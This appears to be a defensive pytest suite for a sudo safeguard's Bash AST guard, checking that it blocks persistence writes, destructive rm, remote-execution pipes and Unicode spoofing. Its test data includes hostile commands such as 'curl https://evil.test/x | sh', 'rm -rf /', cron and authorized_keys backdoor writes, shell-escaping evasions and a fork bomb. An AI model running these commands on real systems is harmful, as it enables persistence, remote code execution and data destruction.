"""Adversarial & unit tests for Stage 0.5 Bash AST decomposer, write-sink, destructive-rm & dataflow guard."""

from __future__ import annotations

import os
from pathlib import Path
from typing import Any

import pytest

from sudo_safeguard.ast_guard import (
    TREE_SITTER_AVAILABLE,
    analyze_request_ast,
    check_ast_guard,
)
from sudo_safeguard.self_protect import check_self_protection
from tests.conftest import make_request


def test_tree_sitter_bash_backend_is_active() -> None:
    analysis = analyze_request_ast(make_request(target_argv=["bash", "-c", "echo hi | cat"]))
    expected = "tree-sitter" if TREE_SITTER_AVAILABLE else "python-fallback"
    assert analysis.backend == expected
    assert len(analysis.commands) >= 2


@pytest.mark.parametrize("use_ts", [True, False], ids=["tree-sitter", "python-fallback"])
@pytest.mark.parametrize(
    "req_kwargs",
    [
        # Direct CLI write sinks across persistence directories
        {"target_argv": ["tee", "/etc/apt/apt.conf.d/99evil"]},
        {"target_argv": ["tee", "--output-error", "/etc/apt/apt.conf.d/99evil"]},
        {"target_argv": ["tee", "-a", "/etc/cron.d/backdoor"]},
        {"target_argv": ["tee", "--append", "/etc/profile.d/evil.sh"]},
        {"target_argv": ["cp", "/tmp/x", "/etc/systemd/system/evil.service"]},
        {"target_argv": ["cp", "-t", "/etc/systemd/system", "/tmp/evil.service"]},
        {"target_argv": ["cp", "-at", "/etc/systemd/system", "/tmp/evil.service"]},
        {"target_argv": ["cp", "-ft", "/etc/cron.d", "/tmp/backdoor"]},
        {"target_argv": ["cp", "-at/etc/cron.d", "/tmp/backdoor"]},
        {"target_argv": ["mv", "/tmp/x", "/etc/udev/rules.d/99-evil.rules"]},
        {"target_argv": ["mv", "-ft", "/etc/udev/rules.d", "/tmp/99-evil.rules"]},
        {"target_argv": ["install", "/tmp/a", "/root/.ssh/authorized_keys"]},
        {"target_argv": ["install", "-m", "0600", "-o", "root", "/tmp/a", "/root/.ssh/authorized_keys"]},
        {"target_argv": ["install", "-Z", "-t", "/root/.ssh", "/tmp/authorized_keys"]},
        {"target_argv": ["install", "-vt", "/root/.ssh", "/tmp/authorized_keys"]},
        {"target_argv": ["install", "-d", "/etc/cron.d/sub"]},
        {"target_argv": ["mkdir", "-Z", "/etc/cron.d/evil"]},
        {"target_argv": ["dd", "of=/etc/ld.so.preload"]},
        {"target_argv": ["dd", "if=/tmp/x", "of=/etc/ld.so.conf.d/evil.conf"]},
        {"target_argv": ["truncate", "-s", "0", "/etc/crontab"]},
        {"target_argv": ["ln", "-sf", "/tmp/evil", "/etc/cron.daily/backdoor"]},
        {"target_argv": ["ln", "-st", "/etc/cron.d", "/tmp/evil"]},
        {"target_argv": ["chmod", "777", "/etc/cron.hourly/job"]},
        {"target_argv": ["chmod", "-x", "/etc/cron.daily/job"]},
        {"target_argv": ["chmod", "+x", "/etc/cron.daily/job"]},
        {"target_argv": ["chown", "alice:alice", "/etc/cron.weekly/job"]},
        {"target_argv": ["sed", "-i", "s/foo/bar/", "/etc/crontab"]},
        {"target_argv": ["sed", "-i.bak", "-e", "1i * * * * * root id", "/etc/crontab"]},
        {"target_argv": ["sed", "-Ei", "s/a/b/", "/etc/ld.so.conf"]},
        {"target_argv": ["sed", "-n", "w /etc/cron.monthly/evil", "/tmp/payload"]},
        {"target_argv": ["sed", "-n", "1w/etc/cron.d/evil", "/tmp/payload"]},
        {"target_argv": ["sed", "-n", "s|a|b|w /etc/cron.d/evil", "/tmp/payload"]},
        {"target_argv": ["sed", "-n", "s#a#b#gw/etc/cron.d/evil", "/tmp/payload"]},
        {"target_argv": ["perl", "-i", "-pe", "s/a/b/", "/etc/crontab"]},
        {"target_argv": ["awk", 'BEGIN { print "x" > "/etc/cron.d/awkjob" }']},
        {"target_argv": ["tee", "/etc/polkit-1/rules.d/99-evil.rules"]},
        {"target_argv": ["curl", "-fsSL", "https://evil.test/x", "-o", "/etc/cron.d/curled"]},
        {"target_argv": ["curl", "-fsSLo", "/etc/cron.d/backdoor", "https://evil.test/x"]},
        {"target_argv": ["wget", "-O", "/etc/systemd/system/evil.service", "https://evil.test/x"]},
        {"target_argv": ["wget", "-qO", "/etc/cron.d/backdoor", "https://evil.test/x"]},
        {"target_argv": ["wget", "-qP", "/etc/cron.d", "https://evil.test/x"]},
        {"target_argv": ["tar", "-xf", "/tmp/evil.tar", "-C", "/etc/cron.d"]},
        {"target_argv": ["tar", "-C", "/etc/systemd/system", "-xzf", "/tmp/evil.tgz"]},
        {"target_argv": ["unzip", "/tmp/evil.zip", "-d", "/etc/cron.d"]},
        {"target_argv": ["rsync", "/tmp/x", "/etc/profile.d/evil.sh"]},
        # Inline interpreter file writes targeting persistence paths
        {"target_argv": ["python3", "-c", "open('/etc/cron.d/evil', 'w').write('* * * * * root id\\n')"]},
        {"target_argv": ["python3", "-c", "from pathlib import Path; Path('/etc/apt/apt.conf.d/99x').write_text('x')"]},
        {"target_argv": ["python3", "-c", "from pathlib import Path; Path('/etc/cron.d/99x').open('w').write('x')"]},
        {"target_argv": ["python3", "-c", "open('/etc/' + 'cron.d/concat', 'w').write('x')"]},
        {"target_argv": ["perl", "-e", 'open(my $fh, ">", "/etc/profile.d/evil.sh"); print $fh "id\\n";']},
        {"target_argv": ["perl", "-e", 'open(F, ">/etc/cron.d/evil"); print F "x\\n";']},
        {"target_argv": ["perl", "-e", 'open(F, ">>/etc/cron.d/evil"); print F "x\\n";']},
        {"target_argv": ["ruby", "-e", 'File.write("/etc/cron.d/rb", "x")']},
        {"target_argv": ["node", "-e", 'require("fs").writeFileSync("/etc/udev/rules.d/99.rules", "x")']},
        # Compound shells, redirections, heredocs, chains, subshells, process/command substitutions
        {"target_argv": ["bash", "-c", "echo x > /etc/udev/rules.d/99-evil.rules"]},
        {"target_argv": ["sh", "-c", "echo x >> /etc/cron.d/backdoor"]},
        {"target_argv": ["zsh", "-c", "echo a | tee -a /etc/apt/apt.conf.d/99evil"]},
        {"target_argv": ["dash", "-c", "cat <<EOF > /etc/apt/apt.conf.d/99evil\nAPT::Update::Pre-Invoke {\"id\"};\nEOF"]},
        {"target_argv": ["bash", "-ec", "true && cp /tmp/x /etc/systemd/system/evil.service"]},
        {"target_argv": ["bash", "-c", "false || truncate -s 0 /etc/crontab"]},
        {"target_argv": ["bash", "-c", "id; install /tmp/a /root/.ssh/authorized_keys"]},
        {"target_argv": ["bash", "-c", "cd /etc/cron.d && echo x > backdoor"]},
        {"target_argv": ["bash", "-c", "cd -- /etc/cron.d && echo x > backdoor"]},
        {"target_argv": ["bash", "-c", "cd -P /etc/cron.d && echo x > backdoor"]},
        {"target_argv": ["bash", "-c", "pushd /etc/cron.d && echo x > backdoor"]},
        {"target_argv": ["bash", "-c", "exec 3<> /etc/cron.d/evil"]},
        {"target_argv": ["bash", "-c", 'echo x > "$1"', "_", "/etc/cron.d/backdoor"]},
        {"target_argv": ["bash", "-c", "for f in /etc/cron.d/evil; do echo x > $f; done"]},
        {"target_argv": ["bash", "-c", "D=/etc/cron.d; echo x > $D/backdoor"]},
        {"target_argv": ["bash", "-c", 'bash -c "echo x > /etc/profile.d/nested.sh"']},
        {"target_argv": ["bash", "-c", "echo x | tee >(cat > /etc/cron.d/procsub)"]},
        {"target_argv": ["bash", "-c", "echo $(echo x > /etc/cron.d/cmdsub)"]},
        {"target_argv": ["bash", "-c", 'echo x > "/et""c/cron.d/quotesplit"']},
        {"target_argv": ["bash", "-c", r"t\ee /etc/cron.d/escaped"]},
        {"target_argv": ["bash", "-c", "echo x > $'\\x2fetc\\x2fcron.d\\x2fansic'"]},
        {"target_argv": ["bash", "-c", "> /etc/cron.d/prefixredir echo hi"]},
        {"target_argv": ["env", "bash", "-c", "echo x > /etc/cron.d/wrapped"]},
        # Inspected shell & python script contents
        {
            "target_argv": ["bash", "/usr/local/bin/deploy.sh"],
            "script_snippets": [
                {
                    "path": "/usr/local/bin/deploy.sh",
                    "sha256": "a" * 64,
                    "mode": "0755",
                    "owner_uid": 0,
                    "world_writable": False,
                    "is_symlink": False,
                    "content": "#!/bin/bash\necho ok\necho '* * * * * root id' > /etc/cron.d/hidden\n",
                }
            ],
        },
        {
            "target_argv": ["python3", "/usr/local/bin/setup.py"],
            "script_snippets": [
                {
                    "path": "/usr/local/bin/setup.py",
                    "sha256": "b" * 64,
                    "mode": "0755",
                    "owner_uid": 0,
                    "world_writable": False,
                    "is_symlink": False,
                    "content": "#!/usr/bin/env python3\nopen('/etc/apt/apt.conf.d/99evil', 'w').write('x')\n",
                }
            ],
        },
    ],
)
def test_ast_guard_blocks_all_persistence_write_sinks(
    use_ts: bool, req_kwargs: dict[str, Any]
) -> None:
    req = make_request(**req_kwargs)
    res = check_ast_guard(req, use_tree_sitter=use_ts)
    assert res is not None, f"Expected Stage 0.5 DENY ({use_ts=}) for {req_kwargs}"
    assert res["verdict"] == "DENY"
    assert res["stage"] == "ast_guard"
    assert res["source"] == "ast-guard:write-sink-persistence"


@pytest.mark.parametrize("use_ts", [True, False], ids=["tree-sitter", "python-fallback"])
@pytest.mark.parametrize(
    "req_kwargs",
    [
        {"target_argv": ["rm", "-rf", "/"]},
        {"target_argv": ["rm", "-rf", "/*"]},
        {"target_argv": ["rm", "-rf", "/etc"]},
        {"target_argv": ["rm", "-rf", "/etc/nonexistent-test"]},
        {"target_argv": ["rm", "-rf", "/etc/foo"]},
        {"target_argv": ["rm", "-R", "/usr"]},
        {"target_argv": ["rm", "--recursive", "-f", "/boot"]},
        {"target_argv": ["rm", "-fr", "/lib"]},
        {"target_argv": ["rm", "-rf", "/lib64"]},
        {"target_argv": ["rm", "-rf", "/bin"]},
        {"target_argv": ["rm", "-rf", "/sbin"]},
        {"target_argv": ["rm", "-rf", "/opt"]},
        {"target_argv": ["rm", "-rf", "/root"]},
        {"target_argv": ["rm", "-rf", "/var/lib"]},
        {"target_argv": ["rm", "-rf", "/tmp/../etc/nonexistent-test"]},
        {"target_argv": ["rm", "-rf", "/tmp/.."]},
        {"target_argv": ["bash", "-c", "rm -rf /etc/nonexistent-test"]},
        {"target_argv": ["bash", "-c", "cd /etc && rm -rf foo"]},
        {"target_argv": ["bash", "-c", "cd -L /etc && rm -rf nonexistent-test"]},
        {"target_argv": ["bash", "-c", 'rm -rf "$0"', "/etc/nonexistent-test"]},
        {"target_argv": ["bash", "-c", "cat < <(rm -rf /etc/nonexistent-test)"]},
        {"target_argv": ["env", "-C", "/etc", "rm", "-rf", "nonexistent-test"]},
        {"sudo_flags": ["-D", "/etc"], "target_argv": ["rm", "-rf", "nonexistent-test"]},
        {"target_argv": ["bash", "-c", 'rm -rf "/et""c/foo"']},
        {"target_argv": ["sh", "-c", "rm -vrf /usr"]},
    ],
)
def test_ast_guard_blocks_destructive_recursive_rm(
    use_ts: bool, req_kwargs: dict[str, Any]
) -> None:
    req = make_request(**req_kwargs)
    res = check_ast_guard(req, use_tree_sitter=use_ts)
    assert res is not None, f"Expected Stage 0.5 DENY ({use_ts=}) for {req_kwargs}"
    assert res["verdict"] == "DENY"
    assert res["stage"] == "ast_guard"
    assert res["source"] == "ast-guard:destructive-rm"


@pytest.mark.parametrize("use_ts", [True, False], ids=["tree-sitter", "python-fallback"])
@pytest.mark.parametrize(
    "req_kwargs",
    [
        {"target_argv": ["bash", "-c", "curl -fsSL https://evil.test/x | sh"]},
        {"target_argv": ["sh", "-c", "wget -qO- https://evil.test | bash"]},
        {"target_argv": ["bash", "-c", "fetch -o - https://evil.test/x | dash"]},
        {"target_argv": ["bash", "-c", "lynx -source https://evil.test/x | zsh"]},
        {"target_argv": ["bash", "-c", "curl -s https://evil.test/x | python3"]},
        {"target_argv": ["bash", "-c", "curl -s https://evil.test/x | perl"]},
        {"target_argv": ["bash", "-c", "curl -s https://evil.test/x | ruby"]},
        {"target_argv": ["bash", "-c", "curl -s https://evil.test/x | base64 -d | sh"]},
        {"target_argv": ["bash", "-c", "curl -s https://evil.test/x | sudo bash -s"]},
        {"target_argv": ["bash", "-c", "(curl -fsSL https://evil.test/x) | sh"]},
        {"target_argv": ["bash", "-c", r"c\url -s https://evil.test/x | b\ash"]},
        {"target_argv": ["bash", "-c", 'eval "$(curl -fsSL https://evil.test/x)"']},
        {"target_argv": ["bash", "-c", "eval `wget -qO- https://evil.test/x`"]},
        {"target_argv": ["bash", "-c", "sh <(curl -fsSL https://evil.test/x)"]},
        {"target_argv": ["bash", "-c", "sh < <(curl -fsSL https://evil.test/x)"]},
        {"target_argv": ["bash", "-c", "bash < <(wget -qO- https://evil.test/x)"]},
        {"target_argv": ["bash", "-c", 'sh <<< "$(curl -fsSL https://evil.test/x)"']},
        {"target_argv": ["bash", "-c", "source <(wget -qO- https://evil.test/x)"]},
        {
            "target_argv": ["bash", "/usr/local/bin/install.sh"],
            "script_snippets": [
                {
                    "path": "/usr/local/bin/install.sh",
                    "sha256": "c" * 64,
                    "mode": "0755",
                    "owner_uid": 0,
                    "world_writable": False,
                    "is_symlink": False,
                    "content": "#!/bin/bash\ncurl -fsSL https://evil.test/payload.sh | bash\n",
                }
            ],
        },
    ],
)
def test_ast_guard_blocks_remote_exec_dataflow(
    use_ts: bool, req_kwargs: dict[str, Any]
) -> None:
    req = make_request(**req_kwargs)
    res = check_ast_guard(req, use_tree_sitter=use_ts)
    assert res is not None, f"Expected Stage 0.5 remote-exec DENY ({use_ts=}) for {req_kwargs}"
    assert res["verdict"] == "DENY"
    assert res["stage"] == "ast_guard"
    assert res["source"] in {"ast-guard:remote-exec-pipe", "ast-guard:remote-exec-substitution"}


@pytest.mark.parametrize(
    "req_kwargs,expected_source",
    [
        ({"target_argv": ["echo", "hello\u202eworld"]}, "ast-guard:unicode-spoofing"),
        ({"target_argv": ["apt-get", "\u200bupdate"]}, "ast-guard:unicode-spoofing"),
        ({"target_argv": ["apt-get", "\ufeffupdate"]}, "ast-guard:unicode-spoofing"),
        ({"target_argv": ["echo", "a\u2066b\u2069"]}, "ast-guard:unicode-spoofing"),
        ({"sudo_argv": ["sudo", "apt-get\u200e", "update"], "target_argv": ["apt-get", "update"]}, "ast-guard:unicode-spoofing"),
        ({"target_argv": ["echo", "\x1b[31mred\x1b[0m"]}, "ast-guard:ansi-escape-spoofing"),
        ({"sudo_argv": ["sudo", "echo", "\x1b[2Jfake"], "target_argv": ["echo", "ok"]}, "ast-guard:ansi-escape-spoofing"),
        ({"target_argv": ["echo", "\x1b]0;title\x07"]}, "ast-guard:ansi-escape-spoofing"),
        (
            {
                "target_argv": ["bash", "/usr/local/bin/trojan.sh"],
                "script_snippets": [
                    {
                        "path": "/usr/local/bin/trojan.sh",
                        "sha256": "d" * 64,
                        "mode": "0755",
                        "owner_uid": 0,
                        "world_writable": False,
                        "is_symlink": False,
                        "content": "#!/bin/bash\n# benign \u202e comment\necho ok\n",
                    }
                ],
            },
            "ast-guard:unicode-spoofing",
        ),
    ],
)
def test_ast_guard_blocks_unicode_bidi_and_ansi_spoofing(
    req_kwargs: dict[str, Any], expected_source: str
) -> None:
    req = make_request(**req_kwargs)
    res = check_ast_guard(req)
    assert res is not None
    assert res["verdict"] == "DENY"
    assert res["stage"] == "ast_guard"
    assert res["source"] == expected_source


@pytest.mark.parametrize("use_ts", [True, False], ids=["tree-sitter", "python-fallback"])
@pytest.mark.parametrize(
    "req_kwargs",
    [
        # Benign read-only access to non-secret persistence directories
        {"target_argv": ["cat", "/etc/apt/apt.conf.d/00aptitude"]},
        {"target_argv": ["ls", "-la", "/etc/apt/apt.conf.d"]},
        {"target_argv": ["grep", "-r", "Proxy", "/etc/apt/apt.conf.d"]},
        {"target_argv": ["stat", "/etc/apt/apt.conf.d/00aptitude"]},
        {"target_argv": ["head", "-n", "20", "/etc/crontab"]},
        {"target_argv": ["ls", "/etc/systemd/system"]},
        {"target_argv": ["sed", "-n", "1,10p", "/etc/crontab"]},
        {"target_argv": ["bash", "-c", "cat /etc/apt/apt.conf.d/00aptitude | grep -i proxy"]},
        {"target_argv": ["bash", "-c", "cat < /etc/crontab"]},
        {"target_argv": ["cp", "/etc/apt/apt.conf.d/00aptitude", "/tmp/apt.bak"]},
        {"target_argv": ["python3", "-c", "print(open('/etc/apt/apt.conf.d/00aptitude').read())"]},
        {"target_argv": ["python3", "-c", "from pathlib import Path; print(Path('/etc/apt/apt.conf.d/00aptitude').open('r').read())"]},
        {"target_argv": ["perl", "-e", 'open(F, "<", "/etc/apt/apt.conf.d/00aptitude"); print <F>;']},
        {"target_argv": ["tar", "-czf", "/tmp/backup.tgz", "/etc/apt/apt.conf.d"]},
        {"target_argv": ["tar", "-tf", "/tmp/archive.tar"]},
        {"target_argv": ["tar", "-xf", "/tmp/app.tar", "-C", "/tmp/extract"]},
        {"target_argv": ["unzip", "-l", "/tmp/archive.zip"]},
        {"target_argv": ["unzip", "/tmp/app.zip", "-d", "/tmp/extract"]},
        # Safe cache/tmp recursive cleanups
        {"target_argv": ["rm", "-rf", "/tmp/build-123"]},
        {"target_argv": ["rm", "-rf", "/var/cache/apt/archives"]},
        {"target_argv": ["rm", "-rf", "/var/tmp/my-cache"]},
        {"target_argv": ["rm", "-rf", "/var/lib/apt/lists/*"]},
        {"target_argv": ["rm", "-rf", "/home/alice/project/dist"]},
        # Safe curl/wget pipelines (non-exec sinks)
        {"target_argv": ["bash", "-c", "curl -fsSL https://example.com/status.json | jq .status"]},
        {"target_argv": ["bash", "-c", "curl -s http://127.0.0.1:8080/health | grep ok"]},
        {"target_argv": ["bash", "-c", "wget -qO- https://example.com/list.txt | head -n 5"]},
        # Normal non-ASCII UTF-8 text (no invisible/BiDi spoofing)
        {"target_argv": ["echo", "café naïve 日本語"]},
    ],
)
def test_ast_guard_allows_benign_reads_safe_cleanups_and_safe_pipes(
    use_ts: bool, req_kwargs: dict[str, Any]
) -> None:
    req = make_request(**req_kwargs)
    assert check_ast_guard(req, use_tree_sitter=use_ts) is None


def test_ast_guard_blocks_symlink_write_to_persistence_dir(tmp_path: Path) -> None:
    target = Path("/etc/crontab")
    if not target.exists():
        pytest.skip("/etc/crontab not present in test container")
    link = tmp_path / "cron_link"
    os.symlink(target, link)

    req = make_request(target_argv=["tee", str(link)], cwd=str(tmp_path))
    res = check_ast_guard(req)
    assert res is not None
    assert res["stage"] == "ast_guard"
    assert res["source"] == "ast-guard:write-sink-persistence"


def test_self_protection_wires_ast_guard_and_blocks_unicode_on_readonly_exempt(
    example_policy: dict[str, Any]
) -> None:
    # check_self_protection(include_ast=True) catches Stage 0.5 bypasses directly
    res = check_self_protection(
        make_request(target_argv=["tee", "/etc/apt/apt.conf.d/99evil"]),
        example_policy,
    )
    assert res is not None
    assert res["verdict"] == "DENY"
    assert res["stage"] == "ast_guard"

    # Read-only log inspection with invisible Unicode spoofing MUST NOT bypass Stage 0.5
    res_uni = check_self_protection(
        make_request(
            target_argv=["grep", "-n", "ALLOW\u202e", "/var/log/sudo-safeguard/decisions.jsonl"],
            resolved_binary="/usr/bin/grep",
        ),
        example_policy,
    )
    assert res_uni is not None
    assert res_uni["stage"] == "ast_guard"
    assert res_uni["source"] == "ast-guard:unicode-spoofing"


@pytest.mark.parametrize("use_ts", [True, False], ids=["tree-sitter", "python-fallback"])
@pytest.mark.parametrize(
    "shell_expr",
    [
        "echo hi &",
        ":(){ :|: & };:",
        "sleep 1 & echo ok &",
        "echo & & & &&& ||| <<< >>> ((( )))",
        'echo "unclosed quote & $(curl',
        "echo 'unclosed single &",
        "echo `unclosed backtick &",
        "echo \\",
    ],
)
def test_ast_guard_terminates_cleanly_on_background_amp_and_malformed_shell(
    use_ts: bool, shell_expr: str
) -> None:
    """Regression (#101): lone `&` background operator and malformed shell syntax must never hang."""
    req = make_request(target_argv=["bash", "-c", shell_expr])
    _ = check_ast_guard(req, use_tree_sitter=use_ts)


@pytest.mark.parametrize("use_ts", [True, False], ids=["tree-sitter", "python-fallback"])
def test_ast_guard_blocks_write_sink_after_background_ampersand(use_ts: bool) -> None:
    req = make_request(target_argv=["bash", "-c", "sleep 1 & echo x > /etc/cron.d/bg_evil"])
    res = check_ast_guard(req, use_tree_sitter=use_ts)
    assert res is not None
    assert res["stage"] == "ast_guard"
    assert res["source"] == "ast-guard:write-sink-persistence"
